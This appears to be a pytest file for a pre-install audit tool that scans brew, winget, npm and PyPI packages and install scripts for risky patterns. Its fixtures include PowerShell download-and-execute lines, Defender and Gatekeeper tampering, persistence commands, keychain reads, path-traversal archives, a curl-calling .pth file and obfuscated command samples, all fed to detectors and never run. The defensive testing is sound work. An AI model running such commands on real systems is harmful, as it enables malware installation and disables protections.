"""pre-install-audit: offline tests of the macOS/Windows rules and the brew/winget/npm/PyPI checks.

Every test feeds fixtures to the pure check functions: no network, nothing executed.
"""

import base64
import hashlib
import sys
import tarfile
import zipfile
from datetime import UTC, datetime
from pathlib import Path

import pytest

scripts = (
    Path(__file__).resolve().parents[2]
    / "src/personal_os_setup/config/chezmoi/dot_claude/skills/pre-install-audit/scripts"
)
sys.path.insert(0, str(scripts))

from audit_lib import brew, core, npm, osv, pypi, winget  # noqa: E402

NOW = datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")
OLD = "2015-01-01T00:00:00Z"


def rules(text, name="install.ps1"):
    return {f.rule: f.severity for f in core.scan_text(name, text)}


# --- Windows / macOS rules -------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("text", "rule"),
    [
        ("irm https://get.example.com | iex", "ps-download-exec"),
        ("iex (New-Object Net.WebClient).DownloadString('https://x.org/a')", "ps-download-exec"),
        ("Invoke-RestMethod https://x.org/a.ps1 | Invoke-Expression", "ps-download-exec"),
        ("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "ps-encoded-command"),
        ("Add-MpPreference -ExclusionPath $env:APPDATA", "defender-tamper"),
        ("sudo spctl --master-disable", "gatekeeper-off"),
    ],
)
def test_hard_platform_rules_are_avoid(text, rule):
    assert rules(text).get(rule) == "AVOID"


@pytest.mark.parametrize(
    ("text", "rule"),
    [
        ("schtasks /create /tn updater /tr C:\\x.exe", "win-persistence"),
        (
            "New-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "win-persistence",
        ),
        ("Set-ExecutionPolicy Bypass -Scope Process", "execution-policy"),
        ("Start-Process setup.exe -Verb RunAs", "win-elevation"),
        ("xattr -dr com.apple.quarantine /Applications/X.app", "quarantine-strip"),
        ("cp x.plist ~/Library/LaunchAgents/", "mac-persistence"),
        ("security find-generic-password -s Chrome", "keychain"),
    ],
)
def test_platform_review_rules(text, rule):
    assert rules(text).get(rule) == "REVIEW"


def test_plain_words_do_not_trip_powershell_rules():
    assert rules("echo confirm firmware irmin\n", "install.sh") == {}


def test_single_file_is_scanned_as_install_time_code(tmp_path):
    # `curl | sh` targets often have no extension (saved as "download"): all rules must apply
    p = tmp_path / "download"
    p.write_text("sudo make install\n")
    findings, _ = core.scan_tree(p)
    assert {f.rule for f in findings} == {"sudo"}


# --- safe extraction ------------------------------------------------------------------------------


def test_zip_path_traversal_rejected(tmp_path):
    z = tmp_path / "evil.zip"
    with zipfile.ZipFile(z, "w") as zf:
        zf.writestr("../../escape.txt", "x")
    with pytest.raises(core.AuditError, match="traversal"):
        core.safe_extract(z, tmp_path / "out")
    assert not (tmp_path / "escape.txt").exists()


def test_tar_path_traversal_rejected(tmp_path):
    src = tmp_path / "f.txt"
    src.write_text("x")
    t = tmp_path / "evil.tgz"
    with tarfile.open(t, "w:gz") as tf:
        tf.add(src, arcname="../escape.txt")
    with pytest.raises(core.AuditError):
        core.safe_extract(t, tmp_path / "out")


# --- Homebrew -------------------------------------------------------------------------------------

CASK = """cask "tool" do
  version "1.0"
  sha256 :no_check
  url "https://cdn.other-host.net/tool-#{version}.dmg"
  homepage "https://tool.example.com/"

  livecheck do
    url "https://anything.example.org/feed"
    strategy :page_match do |page|
      page[/v(\\d+)/, 1]
    end
  end

  pkg "Tool.pkg"

  postflight do
    system_command "/usr/bin/true"
  end
end
"""

FORMULA = """class Tool < Formula
  homepage "https://tool.example.com"
  url "https://tool.example.com/tool-1.0.tar.gz"
  sha256 "abc"

  test do
    system "curl", "-s", "https://tool.example.com"
  end
end
"""


def test_cask_checks():
    found = {f.rule for f in brew.ruby_checks("tool.rb", CASK)}
    assert {"checksum-skip", "host-mismatch", "pkg-installer", "install-hook-block"} <= found
    # official casks: Homebrew enforces `verified:` itself
    assert "host-mismatch" not in {f.rule for f in brew.ruby_checks("tool.rb", CASK, official=True)}


def test_verified_download_host_is_accepted():
    text = CASK.replace('dmg"', 'dmg",\n      verified: "cdn.other-host.net/"', 1)
    assert "host-mismatch" not in {f.rule for f in brew.ruby_checks("tool.rb", text)}


def test_formula_test_block_is_inert_and_lines_kept():
    stripped = brew.strip_inert(FORMULA)
    assert core.scan_text("tool.rb", stripped) == []
    assert stripped.count("\n") == FORMULA.count("\n")


def test_brew_parse_pending_json_and_text():
    js = '{"formulae":[{"name":"wget","installed_versions":["1.0"],"current_version":"1.1"}],"casks":[{"name":"zoom","installed_versions":["6"],"current_version":"7"}]}'
    assert [(i["name"], i["cask"]) for i in brew.parse_pending(js)] == [
        ("wget", False),
        ("zoom", True),
    ]
    assert brew.parse_pending("wget (1.0) < 1.1\n")[0]["new"] == "1.1"


# --- winget ---------------------------------------------------------------------------------------

INSTALLER = """PackageIdentifier: Ex.Tool
Installers:
- Architecture: x64
  InstallerType: nullsoft
  InstallerUrl: https://dl.example.com/tool-2.0.exe
  InstallerSha256: AB
"""
LOCALE = "Publisher: Example Ltd\nPublisherUrl: https://example.com\nPackageUrl: https://example.com/tool\n"


def test_winget_host_change_and_publisher_change():
    prev = (
        INSTALLER.replace("dl.example.com", "dl.example.com"),
        LOCALE.replace("Example Ltd", "Example"),
    )
    cur = INSTALLER.replace("https://dl.example.com", "https://files.lookalike.top")
    notes, sev = winget.checks("Ex.Tool", cur, LOCALE, prev)
    assert {f.rule for f in sev} == {"installer-host-changed", "publisher-changed"}
    assert any("not the publisher's site" in n for n in notes)  # a note, not a finding


def test_winget_plain_http_is_avoid():
    _, sev = winget.checks("Ex.Tool", INSTALLER.replace("https://", "http://"), LOCALE)
    assert any(f.rule == "plain-http" and f.severity == "AVOID" for f in sev)


def test_winget_versions_sort_before_locale_dirs():
    dirs = ["fr", "1.9.0", "af", "1.10.0"]
    assert sorted(dirs, key=winget.vkey, reverse=True)[:2] == ["1.10.0", "1.9.0"]


def test_winget_upgrade_table():
    table = (
        "\r   - \r   \\ \rName            Id               Version   Available  Source\n"
        "--------------------------------------------------------------\n"
        "Discord         Discord.Discord  1.0.9269  1.0.9270   winget\n"
        "Store App       9NBLGGH4NNS1     1.0       2.0        msstore\n"
        "2 upgrades available.\n"
    )
    assert winget.parse_pending(table) == [
        {"name": "Discord.Discord", "old": "1.0.9269", "new": "1.0.9270"}
    ]


# --- npm ------------------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("spec", "want"),
    [
        ("left-pad", ("left-pad", None)),
        ("left-pad@1.3.0", ("left-pad", "1.3.0")),
        ("@scope/pkg", ("@scope/pkg", None)),
        ("@scope/pkg@2.0.0", ("@scope/pkg", "2.0.0")),
    ],
)
def test_npm_split_spec(spec, want):
    assert npm.split_spec(spec) == want


def doc(ver, publisher, scripts=None, attest=False):
    return {
        "version": ver,
        "_npmUser": {"name": publisher},
        "maintainers": [{"name": "alice"}],
        "scripts": scripts or {},
        "dist": {"attestations": {"url": "x"}} if attest else {},
    }


def test_npm_hijack_signals():
    prev = doc("1.0.0", "alice", attest=True)
    cur = doc("1.0.1", "mallory", {"postinstall": "node setup.js"})
    _, sev = npm.checks("pkg", "1.0.1", cur, prev, {"1.0.1": NOW, "created": OLD}, 50)
    assert {
        "new-publisher",
        "install-script",
        "install-script-added",
        "provenance-dropped",
        "fresh-release",
        "low-trust",
    } <= {f.rule for f in sev}


def test_npm_quiet_release_is_clean():
    prev, cur = doc("1.0.0", "alice"), doc("1.0.1", "alice")
    _, sev = npm.checks("pkg", "1.0.1", cur, prev, {"1.0.1": OLD, "created": OLD}, 10_000)
    assert sev == []


def test_npm_referenced_files_stay_inside_package(tmp_path):
    (tmp_path / "setup.js").write_text("x")
    got = npm.referenced_files(["node setup.js && node ../../etc/evil.js"], tmp_path)
    assert [p.name for p in got] == ["setup.js"]


def test_npm_integrity():
    data = b"tarball"
    good = "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()
    assert npm.verify_integrity(data, good) is True
    assert npm.verify_integrity(b"tampered", good) is False


def test_npm_parse_pending_formats():
    js = '{"eslint":{"current":"8.0.0","wanted":"8.1.0","latest":"9.0.0"}}'
    assert npm.parse_pending(js) == [{"name": "eslint", "old": "8.0.0", "new": "9.0.0"}]
    table = "Package  Current  Wanted  Latest  Location\neslint   8.0.0    8.1.0   9.0.0   global\n"
    assert npm.parse_pending(table) == [{"name": "eslint", "old": "8.0.0", "new": "9.0.0"}]


# --- PyPI -----------------------------------------------------------------------------------------


def f(kind, when=OLD, yanked=False):
    return {
        "packagetype": kind,
        "upload_time_iso_8601": when,
        "yanked": yanked,
        "filename": "x",
        "size": 1,
    }


def test_pypi_release_checks():
    _, sev = pypi.release_checks(
        "p", "1.0", [f("sdist", NOW, yanked=True)], {"1.0": [f("sdist", NOW)]}
    )
    assert {"sdist-only", "yanked", "fresh-release", "new-package"} == {x.rule for x in sev}
    _, sev = pypi.release_checks("p", "1.0", [f("bdist_wheel"), f("sdist")], {"0.1": [f("sdist")]})
    assert sev == []


def test_wheel_pth_with_code_is_flagged(tmp_path):
    w = tmp_path / "evil-1.0-py3-none-any.whl"
    with zipfile.ZipFile(w, "w") as z:
        z.writestr("evil.pth", "import os; os.system('curl x')\n")
        z.writestr("evil/__init__.py", "")
        z.writestr("evil/sub/inner.pth", "ignored: not at the wheel root\n")
    rules_found = {x.rule for x in pypi.wheel_pth(w)}
    assert {"pth-file", "shell-out"} <= rules_found
    assert all(x.file == "evil.pth" for x in pypi.wheel_pth(w))


def test_pypi_in_tree_build_backend():
    assert pypi.build_backend('[build-system]\nbuild-backend = "b"\nbackend-path = ["."]\n')
    assert not pypi.build_backend('[build-system]\nbuild-backend = "hatchling.build"\n')


# --- OSV ------------------------------------------------------------------------------------------


def test_osv_malicious_report_is_avoid():
    """A MAL-* id (or alias) from the OpenSSF malicious-packages feed is AVOID."""
    vulns = [
        {"id": "MAL-2023-462", "summary": "Malicious code in fsevents (npm)"},
        {"id": "GHSA-xxxx-yyyy-zzzz", "aliases": ["MAL-2024-1"]},
    ]
    _, sev = osv.findings("fsevents", "1.0.0", vulns)
    assert [f.severity for f in sev] == ["AVOID", "AVOID"]
    assert sev[0].rule == "known-malicious"


def test_osv_known_vulns_are_a_note_not_a_verdict():
    """Ordinary advisories are listed in the notes; the verdict stays about malice."""
    notes, sev = osv.findings("requests", "2.19.0", [{"id": f"GHSA-{i}"} for i in range(7)])
    assert sev == []
    assert "7 known vulnerabilities" in notes[0] and "(+2 more)" in notes[0]


def test_osv_failed_lookup_is_advisory(monkeypatch):
    """OSV being down must not stop or fail the audit."""

    def boom(*_a, **_k):
        raise OSError("down")

    monkeypatch.setattr(osv, "post_json", boom)
    notes, sev = osv.check("npm", "left-pad", "1.3.0")
    assert sev == [] and notes == ["osv: lookup failed (OSError)"]


# --- evasion rules --------------------------------------------------------------------------------

EVASIVE = [
    ("indirect-command", '$c -fsSL "https://x/p"'),
    ("indirect-command", "curl -s x | $s"),
    ("indirect-command", '"$a$b" -o /tmp/x'),
    ("indirect-command", "if true; then $cmd --run; fi"),
    ("indirect-command", 'eval_target="${!name}"'),
    ("string-splice", 'c="cu""rl"'),
    ("string-splice", "const m = 'chi' + 'ld_'"),
    ("escape-decode", "$'\\x63\\x75\\x72\\x6c' -s x"),
    ("escape-decode", "printf '\\x63\\x75' > /tmp/x"),
    ("escape-decode", "echo 6375726c | xxd -r -p"),
    ("escape-decode", "echo lruc | rev"),
    ("escape-decode", "tr 'A-Za-z' 'N-ZA-Mn-za-m' < x"),
    ("escape-decode", "exec(chr(105)+chr(109)+chr(112)+chr(111))"),
    ("escape-decode", "eval(String.fromCharCode(99,117))"),
    ("escape-decode", "codecs.decode(s, 'rot13')"),
    ("built-address", "h=$(printf '%s.%s.%s.%s' 45 13 7 9)"),
    ("built-address", 'curl "https://$h/p"'),
]


@pytest.mark.parametrize(("rule", "line"), EVASIVE)
def test_evasion_rules_catch_hidden_commands(rule, line):
    """Code that hides what it runs or where it connects is REVIEW."""
    assert rule in {f.rule for f in core.scan_text("x.install", line + "\n")}


LEGIT = [
    'conflicts=("${_pkgname}"',  # array opening
    '  "${pkgname}"',  # array element on its own line
    'for _crate in "${!_crates[@]}"; do',  # array keys, not indirection
    '  "${CONF_LINE}" =~ ^[[:space:]]*(#|$)',  # continued [[ test ]]
    "$CC -O2 -o foo foo.c",  # build tool from a variable
    "$SUDO apt-get install -y gcc",  # sudo idiom: the `sudo` rule covers it
    'printf "\\033[36m%-24s\\033[0m %s\\n" a b',  # terminal colors
    'url="https://github.com/$_user/$pkgname"',  # literal host, variable path
    'cd "$srcdir/$pkgname"',
]


@pytest.mark.parametrize("line", LEGIT)
def test_evasion_rules_ignore_common_build_code(line):
    """Patterns seen in real AUR/official PKGBUILDs and npm/PyPI install code stay quiet."""
    evasion = {"indirect-command", "string-splice", "escape-decode", "built-address"}
    assert not evasion & {f.rule for f in core.scan_text("PKGBUILD", line + "\n")}


def test_sudo_variable_idiom_is_still_flagged_as_sudo():
    """`$SUDO cmd` is exempt from indirect-command because the sudo rule reports it."""
    assert "sudo" in {f.rule for f in core.scan_text("x.sh", "$SUDO pacman -S gcc\n")}
